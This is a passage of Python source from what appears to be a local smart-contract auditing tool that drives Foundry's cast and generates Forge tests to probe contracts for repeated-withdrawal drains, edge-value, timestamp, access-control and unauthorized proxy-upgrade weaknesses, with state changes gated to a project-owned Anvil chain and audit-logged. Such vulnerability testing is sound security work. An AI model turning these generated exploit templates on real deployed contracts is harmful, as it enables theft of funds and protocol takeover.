        except subprocess.TimeoutExpired as exc:
            return subprocess.CompletedProcess(
                ir_cmd,
                124,
                stdout=exc.stdout or "",
                stderr=(exc.stderr or "") + "\nLOWKEY_FORGE_TIMEOUT true\n",
            )
        return ir_completed

    return completed


def _cast_binary(host) -> str:
    cast = host.tool_path("cast") if hasattr(host, "tool_path") else None
    if cast:
        return cast
    return "cast"


def _cast_exec(host, args: list[str], rpc: str):
    """Run Cast reads normally; gate local state-changing Cast routes."""
    root = _root(host)
    mutation: dict[str, Any] | None = None
    action = str(args[0]).casefold() if args else ""
    rpc_method = str(args[1]).casefold() if action == "rpc" and len(args) > 1 else None
    is_send = action == "send"
    if is_send or action == "rpc":
        if action == "rpc" and (
            rpc_method not in {
                "evm_snapshot", "anvil_snapshot", "evm_revert",
                "evm_setnextblocktimestamp",
            }
            or not operation_safety.is_managed_local_rpc_mutation_method(rpc_method)
        ):
            raise RuntimeError(
                f"Break engine Cast RPC method {rpc_method!r} is not an approved local simulation operation; no request was sent."
            )
        owned, identity, reason = operation_safety.require_managed_local_evm(root, rpc)
        if not owned:
            raise RuntimeError(
                f"Break engine Cast {'send' if is_send else 'RPC mutation'} blocked: "
                f"{reason or 'selected endpoint is not the active project-owned Lowkey Anvil session'}. "
                "No transaction or RPC request was sent."
            )
        if is_send:
            target = str(args[1]) if len(args) > 1 else None
            actor = None
            value = None
            calldata = None
            for index, token in enumerate(args[:-1]):
                if token == "--from":
                    actor = str(args[index + 1])
                elif token == "--value":
                    value = str(args[index + 1])
                elif token == "--data":
                    calldata = str(args[index + 1])
            if not target or not re.fullmatch(r"0x[0-9a-fA-F]{40}", target):
                raise RuntimeError("Break engine Cast send requires an explicit valid target address.")
            if not actor or not re.fullmatch(r"0x[0-9a-fA-F]{40}", actor):
                raise RuntimeError("Break engine Cast send requires an explicit unlocked Anvil actor address.")
            if not calldata or not re.fullmatch(r"0x[0-9a-fA-F]*", calldata):
                raise RuntimeError("Break engine Cast send requires explicit valid calldata.")
            impact = {
                "execution_boundary": "MANAGED_LOCAL_EVM",
                "execution_mode": "LOCAL_STATE_CHANGE",
                "impact_categories": ["BLOCKCHAIN_STATE_MUTATION"],
                "risk_attributes": ["LOCAL_EXPERIMENT", "ROLLBACK_EXPECTED"],
            }
        else:
            impact_model = operation_safety.rpc_method_impact(rpc_method)
            impact = operation_safety.classify_operation(
                "cleanup-destructive" if rpc_method == "evm_revert" else "local-chain-write",
                rpc_url=rpc,
                network=identity,
                execution_boundary="MANAGED_LOCAL_EVM",
                execution_mode=impact_model["execution_mode"],
                impact_categories=impact_model["impact_categories"],
                risk_attributes=impact_model["risk_attributes"],
                irreversible=impact_model["execution_mode"] == "DESTRUCTIVE_ACTION",
            )
        mutation = {
            "command": "break-engine local Cast send" if is_send else f"break-engine local Cast RPC {rpc_method}",
            "execution_boundary": "MANAGED_LOCAL_EVM",
            "execution_mode": impact["execution_mode"],
            "impact_categories": impact["impact_categories"],
            "risk_attributes": impact["risk_attributes"],
            "network_identity": identity,
        }
        if is_send:
            mutation.update({
                "target": target.lower(),
                "actor": actor.lower(),
                "value": value,
                "calldata_sha256": hashlib.sha256(bytes.fromhex(calldata[2:])).hexdigest(),
            })
        else:
            mutation["rpc_method"] = rpc_method
        audit_context = getattr(host, "audit_context", None)
        if audit_context is None or not callable(getattr(audit_context, "emit", None)):
            raise RuntimeError(
                "Break engine mutation is blocked because no project audit journal is available. No request was sent."
            )
        audit_context.emit(
            "operation-impact", root,
            tool="operation-safety", status="attempted",
            summary=mutation["command"],
            data=mutation,
        )

    cmd = [_cast_binary(host), *args, "--rpc-url", rpc]
    try:
        completed = subprocess.run(
            cmd,
            cwd=str(root),
            capture_output=True,
            text=True,
            timeout=30,
            start_new_session=(os.name == "posix"),
        )
    except subprocess.TimeoutExpired as exc:
        completed = subprocess.CompletedProcess(
            cmd,
            124,
            stdout=exc.stdout or "",
            stderr=(exc.stderr or "") + "\nLOWKEY_CAST_TIMEOUT true\n",
        )
    except Exception as exc:
        if mutation is not None:
            try:
                host.audit_context.emit(
                    "operation-impact", root, tool="operation-safety", status="failed",
                    summary=mutation["command"],
                    data={"command": mutation["command"], "error": f"{type(exc).__name__}: {exc}"[:300]},
                )
            except Exception:
                pass
        raise
    if mutation is not None:
        try:
            host.audit_context.emit(
                "operation-impact", root,
                tool="operation-safety",
                status="completed" if completed.returncode == 0 else "failed",
                summary=mutation["command"],
                data={
                    "command": mutation["command"],
                    "return_code": int(completed.returncode),
                    "result_received": completed.returncode == 0,
                },
            )
        except Exception:
            pass
    return completed


def _cast_int(text_value: str) -> int:
    raw = str(text_value or "").strip()
    match = re.search(r"0x[0-9a-fA-F]+|\d+", raw)
    if not match:
        return 0
    token = match.group(0)
    return int(token, 16) if token.lower().startswith("0x") else int(token)


def _cast_snapshot(host, rpc: str):
    result = _cast_exec(host, ["rpc", "evm_snapshot"], rpc)
    if result.returncode != 0:
        result = _cast_exec(host, ["rpc", "anvil_snapshot"], rpc)
    if result.returncode != 0:
        return None
    return (result.stdout or "").strip().splitlines()[-1] if result.stdout else None


def _cast_revert(host, rpc: str, snapshot: str | None):
    if not snapshot:
        return
    _cast_exec(host, ["rpc", "evm_revert", snapshot], rpc)


def _cast_balance(host, rpc: str, address: str) -> int:
    result = _cast_exec(host, ["balance", address], rpc)
    return _cast_int(result.stdout)


def _has_runtime_bytecode(value: str) -> bool:
    """True only when cast returned non-empty, non-zero EVM runtime bytecode."""
    raw = re.sub(r"\s+", "", str(value or "")).lower()
    if raw.startswith("0x"):
        raw = raw[2:]
    if not raw or not re.fullmatch(r"[0-9a-f]+", raw):
        return False
    return any(character != "0" for character in raw)


def _filter_runtime_targets(host, targets: list[Target], rpc: str):
    """Do not run a local attack against remembered addresses with no code."""
    live: list[Target] = []
    rejected: list[dict[str, str]] = []
    for target in targets:
        try:
            result = _cast_exec(host, ["code", target.address], rpc)
            if result.returncode != 0:
                detail = (result.stderr or result.stdout or "cast code failed").strip()
                rejected.append({
                    "address": target.address,
                    "reason": "runtime bytecode could not be verified: " + detail[-400:],
                })
            elif not _has_runtime_bytecode(result.stdout):
                rejected.append({
                    "address": target.address,
                    "reason": "no runtime bytecode exists at this address on the selected Anvil chain",
                })
            else:
                live.append(target)
        except Exception as exc:
            rejected.append({
                "address": target.address,
                "reason": f"runtime bytecode check failed: {type(exc).__name__}: {exc}",
            })
    return live, rejected


def _cast_send(
    host,
    rpc: str,
    target: Target,
    calldata: str,
    value: str,
    actor: str,
):
    value_arg = str(value or "0").replace(" ", "")
    if value_arg in {"", "0", "0wei"}:
        value_arg = "0"
    args = [
        "send",
        target.address,
        "--data", calldata,
        "--unlocked",
        "--from", actor,
        "--value", value_arg,
    ]
    return _cast_exec(host, args, rpc)


def _run_simple_evm_family(
    host,
    config,
    rpc: str,
    target: Target,
    fn: dict[str, Any],
    family: str,
    opts,
    rng,
) -> AttackResult:
    """Execute families that only require local JSON-RPC + ABI calldata.

    This path is the cross-framework bridge: Vyper and Hardhat projects can use
    it without a Forge test tree. It is still strictly local because the caller
    must already have a detected Anvil-compatible RPC.
    """
    signature = _format_signature(fn, host)
    actor_accounts = _anvil_accounts(host, config)
    if not actor_accounts:
        return AttackResult(
            family, target.contract, target.address, signature, "BLOCKED",
            "No unlocked local Anvil accounts were detected.",
            detail={"reason_code": "no_unlocked_anvil_accounts"},
        )
    actor = actor_accounts[1] if len(actor_accounts) > 1 else actor_accounts[0]
    mode = "one" if family in {"replay", "accounting", "access"} else "zero"
    values = _make_value(host, fn, rng, mode, config)
    calldata, error = _encode_call(host, config, target, fn, values)
    if not calldata:
        return AttackResult(
            family, target.contract, target.address, signature, "BLOCKED",
            f"Could not encode a generic call: {error}",
            detail={"reason_code": "call_encoding_failed", "error": str(error or "")},
        )
    value = _payable_value(fn, opts, "small")

    snapshot = _cast_snapshot(host, rpc)
    if not snapshot:
        return AttackResult(
            family, target.contract, target.address, signature, "BLOCKED",
            "Local RPC does not expose evm_snapshot/anvil_snapshot.",
            detail={"reason_code": "snapshot_unavailable"},
        )

    try:
        before_target = _cast_balance(host, rpc, target.address)
        before_actor = _cast_balance(host, rpc, actor)
        first = _cast_send(host, rpc, target, calldata, value, actor)
        mid_target = _cast_balance(host, rpc, target.address)
        mid_actor = _cast_balance(host, rpc, actor)

        second = None
        after_target = mid_target
        after_actor = mid_actor
        second_gain = 0
        second_outflow = 0
        zero_success = False
        max_success = False

        if family in {"replay", "accounting"}:
            second = _cast_send(host, rpc, target, calldata, value, actor)
            after_target = _cast_balance(host, rpc, target.address)
            after_actor = _cast_balance(host, rpc, actor)
            second_outflow = max(0, mid_target - after_target)
            # Gas means an actor's raw balance can decrease even when they receive
            # funds, so target-side outflow is the safer generic signal here.
            second_gain = max(0, after_actor - mid_actor)
        elif family == "boundary":
            zero_values = _make_value(host, fn, rng, "zero", config)
            max_values = _make_value(host, fn, rng, "max", config)
            zero_data, zero_error = _encode_call(host, config, target, fn, zero_values)
            max_data, max_error = _encode_call(host, config, target, fn, max_values)
            if not zero_data or not max_data:
                reason = zero_error or max_error or "could not encode edge values"
                return AttackResult(
                    family, target.contract, target.address, signature, "BLOCKED", reason,
                    detail={"reason_code": "edge_call_encoding_failed"},
                )
            _cast_revert(host, rpc, snapshot)
            zero = _cast_send(host, rpc, target, zero_data, value, actor)
            zero_success = zero.returncode == 0
            _cast_revert(host, rpc, snapshot)
            maximum = _cast_send(host, rpc, target, max_data, value, actor)
            max_success = maximum.returncode == 0
        elif family == "time":
            # Timestamp manipulation is intentionally observational here: without a
            # protocol-specific invariant, changed return/output is a lead, not BREAK.
            _cast_exec(host, ["rpc", "evm_setNextBlockTimestamp", "100000"], rpc)
            first = _cast_send(host, rpc, target, calldata, value, actor)
            _cast_exec(host, ["rpc", "evm_setNextBlockTimestamp", "200000"], rpc)
            second = _cast_send(host, rpc, target, calldata, value, actor)

        first_success = first.returncode == 0 if first is not None else False
        second_success = second.returncode == 0 if second is not None else False
        is_break = (
            family in {"replay", "accounting"}
            and second_success
            and second_outflow > 1
            and second_gain > 0
        ) or (
            family == "access"
            and first_success
            and bool(PRIVILEGED_RE.search(str(fn.get("name") or "")))
        )

        lines = [
            f"LOWKEY_BREAK_FAMILY {family}",
            f"FIRST_SUCCESS {str(first_success).lower()}",
            f"SECOND_SUCCESS {str(second_success).lower()}",
            f"SECOND_ATTACKER_GAIN {second_gain}",
            f"SECOND_TARGET_OUTFLOW {second_outflow}",
            f"ZERO_SUCCESS {str(zero_success).lower()}",
            f"MAX_SUCCESS {str(max_success).lower()}",
            f"TARGET_BEFORE {before_target}",
            f"TARGET_AFTER {after_target}",
            f"LOWKEY_BREAK {str(is_break).lower()}",
        ]
        evidence = _write_json(host, f"cast_{target.contract}_{_function_name(signature)}_{family}", {
            "backend": "evm-cast",
            "family": family,
            "target": asdict(target),
            "function": signature,
            "actor": actor,
            "calldata": calldata,
            "value": value,
            "output": lines,
        })
        result = _result_from_output(
            host,
            family=family,
            target=target,
            function=signature,
            output="\\n".join(lines),
            evidence_path=str(evidence),
        )
        result.detail = result.detail or {}
        result.detail.update({"backend": "evm-cast", "actor": actor, "before_actor": before_actor, "after_actor": after_actor})
        return result
    finally:
        _cast_revert(host, rpc, snapshot)


def _render_common_header() -> str:
    return """// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {console2} from "forge-std/console2.sol";

library LowkeyABIPatch {
    function replaceAddress(bytes memory data, address placeholder, address actor)
        internal pure returns (bytes memory)
    {
        uint256 marker = uint256(uint160(placeholder));
        uint256 replacement = uint256(uint160(actor));
        // ABI argument words start four bytes after the function selector.
        for (uint256 offset = 4; offset + 32 <= data.length; offset += 32) {
            uint256 word;
            assembly ("memory-safe") { word := mload(add(add(data, 32), offset)) }
            if (word == marker) {
                assembly ("memory-safe") { mstore(add(add(data, 32), offset), replacement) }
            }
        }
        return data;
    }
}
"""


def _find_asset_getter_signature(functions: list[dict[str, Any]]) -> str | None:
    """Find a conventional no-argument getter exposing an ERC-20 asset address."""
    preferred = {
        "staketoken": 120,
        "collateraltoken": 115,
        "deposittoken": 110,
        "paymenttoken": 105,
        "underlying": 100,
        "asset": 95,
        "token": 90,
    }
    candidates: list[tuple[int, str]] = []
    for item in functions:
        if not isinstance(item, dict):
            continue
        if str(item.get("stateMutability") or "").lower() not in {"view", "pure"}:
            continue
        if item.get("inputs") or len(item.get("outputs") or []) != 1:
            continue
        if str((item.get("outputs") or [{}])[0].get("type") or "").lower() != "address":
            continue
        name = str(item.get("name") or "")
        score = preferred.get(name.lower())
        if score is None:
            continue
        candidates.append((score, _format_signature(item, None)))
    if not candidates:
        return None
    candidates.sort(key=lambda value: (-value[0], value[1]))
    return candidates[0][1]


def _render_repeat_test(
    target: Target,
    fn: dict[str, Any],
    signature: str,
    values: list[str],
    value: str,
    label: str,
    seed_fund: str | None,
    setup_signature: str | None = None,
    entitlement_signature: str | None = None,
    asset_signature: str | None = None,
    setup_params: list[dict[str, Any]] | None = None,
    setup_payable: bool | None = None,
    payload_calldata: str | None = None,
    setup_calldata: str | None = None,
):
    target_lit = f"address(uint160(0x00{target.address[2:].lower()}))"
    params = list(fn.get("inputs") or [])
    if payload_calldata:
        argument_declarations, expressions = "", []
    else:
        argument_declarations, expressions = _solidity_argument_declarations(
            params, values, "target", address_expression="ATTACKER"
        )
    setup_params = list(setup_params) if setup_params is not None else []
    if setup_calldata:
        setup_declarations, setup_call = "", (
            f'LowkeyABIPatch.replaceAddress(hex"{setup_calldata[2:]}", '
            f'address(uint160(0x00{ABI_ADDRESS_SENTINEL[2:]})), ATTACKER)'
        )
    else:
        setup_values = _setup_argument_samples(setup_params) if setup_signature else []
        setup_declarations, setup_expressions = _solidity_argument_declarations(
            setup_params, setup_values, "setup", address_expression="ATTACKER",
            uint_expression="tokenFundingAmount" if asset_signature else "1",
        ) if setup_signature else ("", [])
        setup_suffix = ", " + ", ".join(setup_expressions) if setup_expressions else ""
        setup_call = f'abi.encodeWithSignature("{setup_signature}"{setup_suffix})' if setup_signature else ""
    payable_setup = True if setup_payable is None else setup_payable
    setup_value = "0" if asset_signature else (_solidity_amount_literal(seed_fund) if seed_fund and payable_setup else ("2 wei" if setup_signature and payable_setup else "0"))
    payload_expr = (
        f'LowkeyABIPatch.replaceAddress(hex"{payload_calldata[2:]}", '
        f'address(uint160(0x00{ABI_ADDRESS_SENTINEL[2:]})), ATTACKER)' if payload_calldata else (
            f'abi.encodeWithSignature("{signature}", {", ".join(expressions)})'
            if expressions else f'abi.encodeWithSignature("{signature}")'
        )
    )

    setup_block = ""
    if seed_fund and setup_signature:
        seed_amount = _solidity_amount_literal(seed_fund)
        setup_block += f"""
{setup_declarations}
        bytes memory setupData = {setup_call};
        vm.prank(ATTACKER);
        (bool setupSuccess, bytes memory setupReturndata) = TARGET.call{{value: {setup_value}}}(setupData);
        console2.log("SETUP_SUCCESS", setupSuccess);
        console2.log("SETUP_RETURNDATA_LENGTH", setupReturndata.length);
        console2.logBytes(setupReturndata);
        """
    elif seed_fund:
        seed_amount = _solidity_amount_literal(seed_fund)
        setup_block += f'        vm.deal(TARGET, {seed_amount});\n'
    elif setup_signature:
        setup_block += f"""
{setup_declarations}
        bytes memory setupData = {setup_call};
        vm.prank(ATTACKER);
        (bool setupSuccess, bytes memory setupReturndata) = TARGET.call{{value: {setup_value}}}(setupData);
        console2.log("SETUP_SUCCESS", setupSuccess);
        console2.log("SETUP_RETURNDATA_LENGTH", setupReturndata.length);
        console2.logBytes(setupReturndata);
        """

    entitlement_before = """
        uint256 entitlementBefore = 0;
        bool entitlementReadOk = false;
"""
    entitlement_after_first = """
        uint256 entitlementAfterFirst = 0;
"""
    entitlement_after_second = """
        uint256 entitlementAfterSecond = 0;
"""
    asset_discovery = """
        address assetToken = address(0);
        bool assetReadOk = false;
        bool assetDecimalsVerified = false;
        uint256 assetDecimals = 0;
        string memory assetDecimalsSource = "not_applicable";
        uint256 tokenFundingAmount = 1;
        bool tokenApprovalAttempted = false;
        bool tokenApprovalSuccess = false;
        uint256 attackerTokenBefore = 0;
        uint256 attackerTokenMid = 0;
        uint256 attackerTokenAfter = 0;
        uint256 targetTokenBefore = 0;
        uint256 targetTokenMid = 0;
        uint256 targetTokenAfter = 0;
"""
    asset_baseline = ""
    if asset_signature:
        asset_discovery = f"""
        address assetToken = address(0);
        bool assetReadOk = false;
        bool assetDecimalsVerified = false;
        uint256 assetDecimals = 18;
        string memory assetDecimalsSource = "fallback_18_unverified";
        uint256 tokenFundingAmount = 1e18;
        bool tokenApprovalAttempted = false;
        bool tokenApprovalSuccess = false;
        {{
            (bool ok, bytes memory data) = TARGET.staticcall(
                abi.encodeWithSignature("{asset_signature}")
            );
            assetReadOk = ok && data.length >= 32;
            if (assetReadOk) {{
                assetToken = abi.decode(data, (address));
                assetReadOk = assetToken != address(0) && assetToken.code.length > 0;
                if (!assetReadOk) assetDecimalsSource = "asset_unavailable_fallback_18";
            }}
        }}
        uint256 attackerTokenBefore = 0;
        uint256 attackerTokenMid = 0;
        uint256 attackerTokenAfter = 0;
        uint256 targetTokenBefore = 0;
        uint256 targetTokenMid = 0;
        uint256 targetTokenAfter = 0;
        if (assetReadOk) {{
            (bool decimalsOk, bytes memory decimalsData) = assetToken.staticcall(
                abi.encodeWithSignature("decimals()")
            );
            if (decimalsOk && decimalsData.length == 32) {{
                uint256 reportedDecimals = abi.decode(decimalsData, (uint256));
                if (reportedDecimals <= 77) {{
                    assetDecimals = reportedDecimals;
                    assetDecimalsVerified = true;
                    assetDecimalsSource = "erc20.decimals()";
                    tokenFundingAmount = 10 ** assetDecimals;
                }}
            }}
            deal(assetToken, ATTACKER, tokenFundingAmount);
            tokenApprovalAttempted = true;
            tokenApprovalSuccess = _lowkeySafeApprove(assetToken, TARGET, type(uint256).max);
        }}
"""
        asset_baseline = """
        if (assetReadOk) {
            attackerTokenBefore = IERC20Lowkey(assetToken).balanceOf(ATTACKER);
            targetTokenBefore = IERC20Lowkey(assetToken).balanceOf(TARGET);
        }
"""

    if entitlement_signature:
        entitlement_before = f"""
        uint256 entitlementBefore = 0;
        bool entitlementReadOk = false;
        {{
            (bool ok, bytes memory data) = TARGET.staticcall(
                abi.encodeWithSignature("{entitlement_signature}", address(ATTACKER))
            );
            entitlementReadOk = ok && data.length >= 32;
            if (entitlementReadOk) entitlementBefore = abi.decode(data, (uint256));
        }}
"""
        entitlement_after_first = f"""
        uint256 entitlementAfterFirst = 0;
        {{
            (bool ok, bytes memory data) = TARGET.staticcall(
                abi.encodeWithSignature("{entitlement_signature}", address(ATTACKER))
            );
            if (ok && data.length >= 32) entitlementAfterFirst = abi.decode(data, (uint256));
        }}
"""
        entitlement_after_second = f"""
        uint256 entitlementAfterSecond = 0;
        {{
            (bool ok, bytes memory data) = TARGET.staticcall(
                abi.encodeWithSignature("{entitlement_signature}", address(ATTACKER))
            );
            if (ok && data.length >= 32) entitlementAfterSecond = abi.decode(data, (uint256));
        }}
"""

    return _render_common_header() + f"""
interface IERC20Lowkey {{
    function balanceOf(address account) external view returns (uint256);
}}

contract LowkeyBreakRepeat is Test {{
    address constant TARGET = {target_lit};
    address constant ATTACKER = address(uint160(0x00BEEF000000000000000000000000000000000042));
    bool tokenApprovalResetAttempted;

    function _lowkeyApproveCall(address token, address spender, uint256 amount) internal returns (bool) {{
        vm.prank(ATTACKER);
        (bool ok, bytes memory data) = token.call(
            abi.encodeWithSignature("approve(address,uint256)", spender, amount)
        );
        if (!ok) return false;
        if (data.length == 0) return true;
        if (data.length != 32) return false;
        uint256 returned = abi.decode(data, (uint256));
        return returned == 1;
    }}

    function _lowkeySafeApprove(address token, address spender, uint256 amount) internal returns (bool) {{
        if (_lowkeyApproveCall(token, spender, amount)) return true;
        tokenApprovalResetAttempted = true;
        if (!_lowkeyApproveCall(token, spender, 0)) return false;
        return _lowkeyApproveCall(token, spender, amount);
    }}

    function test_break_repeat() public {{
        // Fund the attacker before any payable setup call. Otherwise a seeded
        // deposit/credit path can revert for lack of ETH and masquerade as a
        // protocol-level accounting observation.
        vm.deal(ATTACKER, 100 ether);
{asset_discovery}
{setup_block}
{entitlement_before}
{asset_baseline}
{argument_declarations}
        bytes memory data = {payload_expr};

        // Measure withdrawal gains only after setup has established the attacker's entitlement.
        uint256 targetBefore = TARGET.balance;
        uint256 attackerBefore = ATTACKER.balance;

        vm.prank(ATTACKER);
        (bool first, bytes memory firstReturndata) = TARGET.call{{value: {value}}}(data);

        uint256 targetMid = TARGET.balance;
        uint256 attackerMid = ATTACKER.balance;
        if (assetReadOk) {{
            targetTokenMid = IERC20Lowkey(assetToken).balanceOf(TARGET);
            attackerTokenMid = IERC20Lowkey(assetToken).balanceOf(ATTACKER);
        }}
{entitlement_after_first}
        vm.prank(ATTACKER);
        (bool second, bytes memory secondReturndata) = TARGET.call{{value: {value}}}(data);

        uint256 targetAfter = TARGET.balance;
        uint256 attackerAfter = ATTACKER.balance;
        if (assetReadOk) {{
            targetTokenAfter = IERC20Lowkey(assetToken).balanceOf(TARGET);
            attackerTokenAfter = IERC20Lowkey(assetToken).balanceOf(ATTACKER);
        }}
{entitlement_after_second}
        uint256 totalGain = attackerAfter > attackerBefore ? attackerAfter - attackerBefore : 0;
        uint256 totalTargetOutflow = targetBefore > targetAfter ? targetBefore - targetAfter : 0;
        uint256 totalTokenGain = assetReadOk && attackerTokenAfter > attackerTokenBefore
            ? attackerTokenAfter - attackerTokenBefore : 0;
        uint256 totalTargetTokenOutflow = assetReadOk && targetTokenBefore > targetTokenAfter
            ? targetTokenBefore - targetTokenAfter : 0;

        console2.log("LOWKEY_BREAK_FAMILY", "{label}");
        console2.log("FIRST_SUCCESS", first);
        console2.log("SECOND_SUCCESS", second);
        console2.log("FIRST_RETURNDATA_LENGTH", firstReturndata.length);
        console2.logBytes(firstReturndata);
        console2.log("SECOND_RETURNDATA_LENGTH", secondReturndata.length);
        console2.logBytes(secondReturndata);
        console2.log("TOTAL_ATTACKER_GAIN", totalGain);
        console2.log("TOTAL_TARGET_OUTFLOW", totalTargetOutflow);
        console2.log("ASSET_GETTER_DISCOVERED", {str(bool(asset_signature)).lower()});
        console2.log("ASSET_TRACKING_AVAILABLE", assetReadOk);
        console2.log("TOKEN_APPROVAL_ATTEMPTED", tokenApprovalAttempted);
        console2.log("TOKEN_APPROVAL_RESET_ATTEMPTED", tokenApprovalResetAttempted);
        console2.log("TOKEN_APPROVAL_SUCCESS", tokenApprovalSuccess);
        console2.log("ASSET_DECIMALS_VERIFIED", assetDecimalsVerified);
        console2.log("ASSET_DECIMALS_FALLBACK_18", assetReadOk && !assetDecimalsVerified);
        console2.log("ASSET_DECIMALS_SOURCE", assetDecimalsSource);
        console2.log("ASSET_DECIMALS", assetDecimals);
        console2.log("ASSET_DECIMALS_SCALE", 10 ** assetDecimals);
        console2.log("TOKEN_FUNDING_AMOUNT", tokenFundingAmount);
        console2.log("TOTAL_ATTACKER_TOKEN_GAIN", totalTokenGain);
        console2.log("TOTAL_TARGET_TOKEN_OUTFLOW", totalTargetTokenOutflow);
        console2.log("ENTITLEMENT_READ_OK", entitlementReadOk);
        console2.log("ENTITLEMENT_BEFORE", entitlementBefore);
        console2.log("ENTITLEMENT_AFTER_FIRST", entitlementAfterFirst);
        console2.log("ENTITLEMENT_AFTER_SECOND", entitlementAfterSecond);

        // A second successful withdrawal is normal when the attacker still has entitlement.
        // BREAK requires demonstrated payout greater than the entitlement recorded before attack.
        bool breakByEntitlement = entitlementReadOk
            && (
                (!assetReadOk && totalGain > entitlementBefore)
                || (assetReadOk && assetDecimalsVerified && totalTokenGain > entitlementBefore)
            );
        // Without an entitlement baseline, repeated value movement is only an
        // observation. Do not label a normal second payout as an accounting BREAK.
        if (breakByEntitlement) {{
            console2.log("LOWKEY_BREAK", true);
        }} else {{
            console2.log("LOWKEY_BREAK", false);
        }}

        targetMid; attackerMid;
    }}
}}
"""


def _render_proxy_upgrade_test(target: Target, signature: str, calldata: str, value: str):
    """Test standard UUPS upgrade entrypoints on an isolated fork."""
    target_lit = f"address(uint160(0x00{target.address[2:].lower()}))"
    value_lit = "0" if value in {"0", "0wei"} else "1"
    slot = "0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"
    if _function_name(signature).lower() == "upgradetoandcall":
        encoded_call = f'abi.encodeWithSignature("{signature}", replacement, bytes(""))'
    else:
        encoded_call = f'abi.encodeWithSignature("{signature}", replacement)'
    return _render_common_header() + f"""
contract LowkeyProxyReplacement {{
    fallback() external payable {{}}

    function proxiableUUID() external pure returns (bytes32) {{
        return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    }}

    function lowkeyProxyMarker(bytes32 challenge) external view returns (bytes32) {{
        return keccak256(abi.encodePacked("LOWKEY_PROXY_ROUTE_PROBE", challenge, address(this)));
    }}
}}

contract LowkeyBreakProxyUpgrade is Test {{
    address constant TARGET = {target_lit};
    address constant ATTACKER = address(uint160(0x00BEEF000000000000000000000000000000000042));
    bytes32 constant IMPLEMENTATION_SLOT = {slot};

    function test_break_proxy_upgrade() public {{
        address replacement = address(new LowkeyProxyReplacement());
        bytes32 routeChallenge = keccak256(
            abi.encodePacked(address(this), replacement, block.number, block.timestamp)
        );
        vm.prank(ATTACKER);
        (bool routeBeforeSucceeded, bytes memory routeBeforeData) =
            TARGET.staticcall(abi.encodeWithSignature("lowkeyProxyMarker(bytes32)", routeChallenge));
        bool markerWasAlreadyReachable = routeBeforeSucceeded
            && routeBeforeData.length == 32
            && abi.decode(routeBeforeData, (bytes32))
                == keccak256(abi.encodePacked("LOWKEY_PROXY_ROUTE_PROBE", routeChallenge, TARGET));

        bytes memory data = {encoded_call};
        bytes32 beforeRaw = vm.load(TARGET, IMPLEMENTATION_SLOT);
        address beforeImplementation = address(uint160(uint256(beforeRaw)));
        require(beforeImplementation != address(0), "no EIP1967 implementation slot");

        vm.deal(ATTACKER, 100 ether);
        vm.prank(ATTACKER);
        (bool success, bytes memory returndata) = TARGET.call{{value: {value_lit}}}(data);

        bytes32 afterRaw = vm.load(TARGET, IMPLEMENTATION_SLOT);
        address afterImplementation = address(uint160(uint256(afterRaw)));
        bool changed = afterRaw != beforeRaw;
        bool candidateInstalled = changed
            && afterImplementation == replacement
            && replacement.code.length > 0;

        vm.prank(ATTACKER);
        (bool routeCallSucceeded, bytes memory routeData) =
            TARGET.staticcall(abi.encodeWithSignature("lowkeyProxyMarker(bytes32)", routeChallenge));
        bool routeConfirmed = !markerWasAlreadyReachable
            && routeCallSucceeded
            && routeData.length == 32
            && abi.decode(routeData, (bytes32))
                == keccak256(abi.encodePacked("LOWKEY_PROXY_ROUTE_PROBE", routeChallenge, TARGET));

        console2.log("LOWKEY_BREAK_FAMILY", "proxy");
        console2.log("UPGRADE_CALL_SUCCESS", success);
        console2.log("IMPLEMENTATION_CHANGED", changed);
        console2.log("CANDIDATE_IMPLEMENTATION_INSTALLED", candidateInstalled);
        console2.log("DELEGATECALL_ROUTE_CONFIRMED", routeConfirmed);
        console2.log("ROUTE_MARKER_PREEXISTED", markerWasAlreadyReachable);
        console2.log("BEFORE_IMPLEMENTATION", beforeImplementation);
        console2.log("AFTER_IMPLEMENTATION", afterImplementation);
        console2.log("RETURNDATA_LENGTH", returndata.length);
        if (!success) console2.logBytes(returndata);
        console2.log("LOWKEY_BREAK", success && candidateInstalled && routeConfirmed);
    }}
}}
"""




def _render_proxy_admin_upgrade_test(admin: Target, proxy_address: str, signature: str):
    """Probe a ProxyAdmin route and inspect state on the separately supplied proxy."""
    admin_lit = f"address(uint160(0x00{admin.address[2:].lower()}))"
    proxy_lit = f"address(uint160(0x00{proxy_address[2:].lower()}))"
    slot = "0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"
    if _function_name(signature).lower() == "upgradeandcall":
        encoded_call = f'abi.encodeWithSignature("{signature}", PROXY, replacement, bytes(""))'
    else:
        encoded_call = f'abi.encodeWithSignature("{signature}", PROXY, replacement)'
    return _render_common_header() + f"""
contract LowkeyProxyReplacement {{
    fallback() external payable {{}}

    function proxiableUUID() external pure returns (bytes32) {{
        return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    }}

    function lowkeyProxyMarker(bytes32 challenge) external view returns (bytes32) {{
        return keccak256(abi.encodePacked("LOWKEY_PROXY_ROUTE_PROBE", challenge, address(this)));
    }}
}}

contract LowkeyBreakProxyAdmin is Test {{
    address constant ADMIN = {admin_lit};
    address constant PROXY = {proxy_lit};
    address constant ATTACKER = address(uint160(0x00BEEF000000000000000000000000000000000042));
    bytes32 constant IMPLEMENTATION_SLOT = {slot};

    function test_break_proxy_admin_upgrade() public {{
        address replacement = address(new LowkeyProxyReplacement());
        bytes32 routeChallenge = keccak256(
            abi.encodePacked(address(this), replacement, block.number, block.timestamp)
        );
        vm.prank(ATTACKER);
        (bool routeBeforeSucceeded, bytes memory routeBeforeData) =
            PROXY.staticcall(abi.encodeWithSignature("lowkeyProxyMarker(bytes32)", routeChallenge));
        bool markerWasAlreadyReachable = routeBeforeSucceeded
            && routeBeforeData.length == 32
            && abi.decode(routeBeforeData, (bytes32))
                == keccak256(abi.encodePacked("LOWKEY_PROXY_ROUTE_PROBE", routeChallenge, PROXY));

        bytes memory data = {encoded_call};
        bytes32 beforeRaw = vm.load(PROXY, IMPLEMENTATION_SLOT);
        address beforeImplementation = address(uint160(uint256(beforeRaw)));
        require(beforeImplementation != address(0), "no EIP1967 implementation slot");

        vm.prank(ATTACKER);
        (bool success, bytes memory returndata) = ADMIN.call(data);

        bytes32 afterRaw = vm.load(PROXY, IMPLEMENTATION_SLOT);
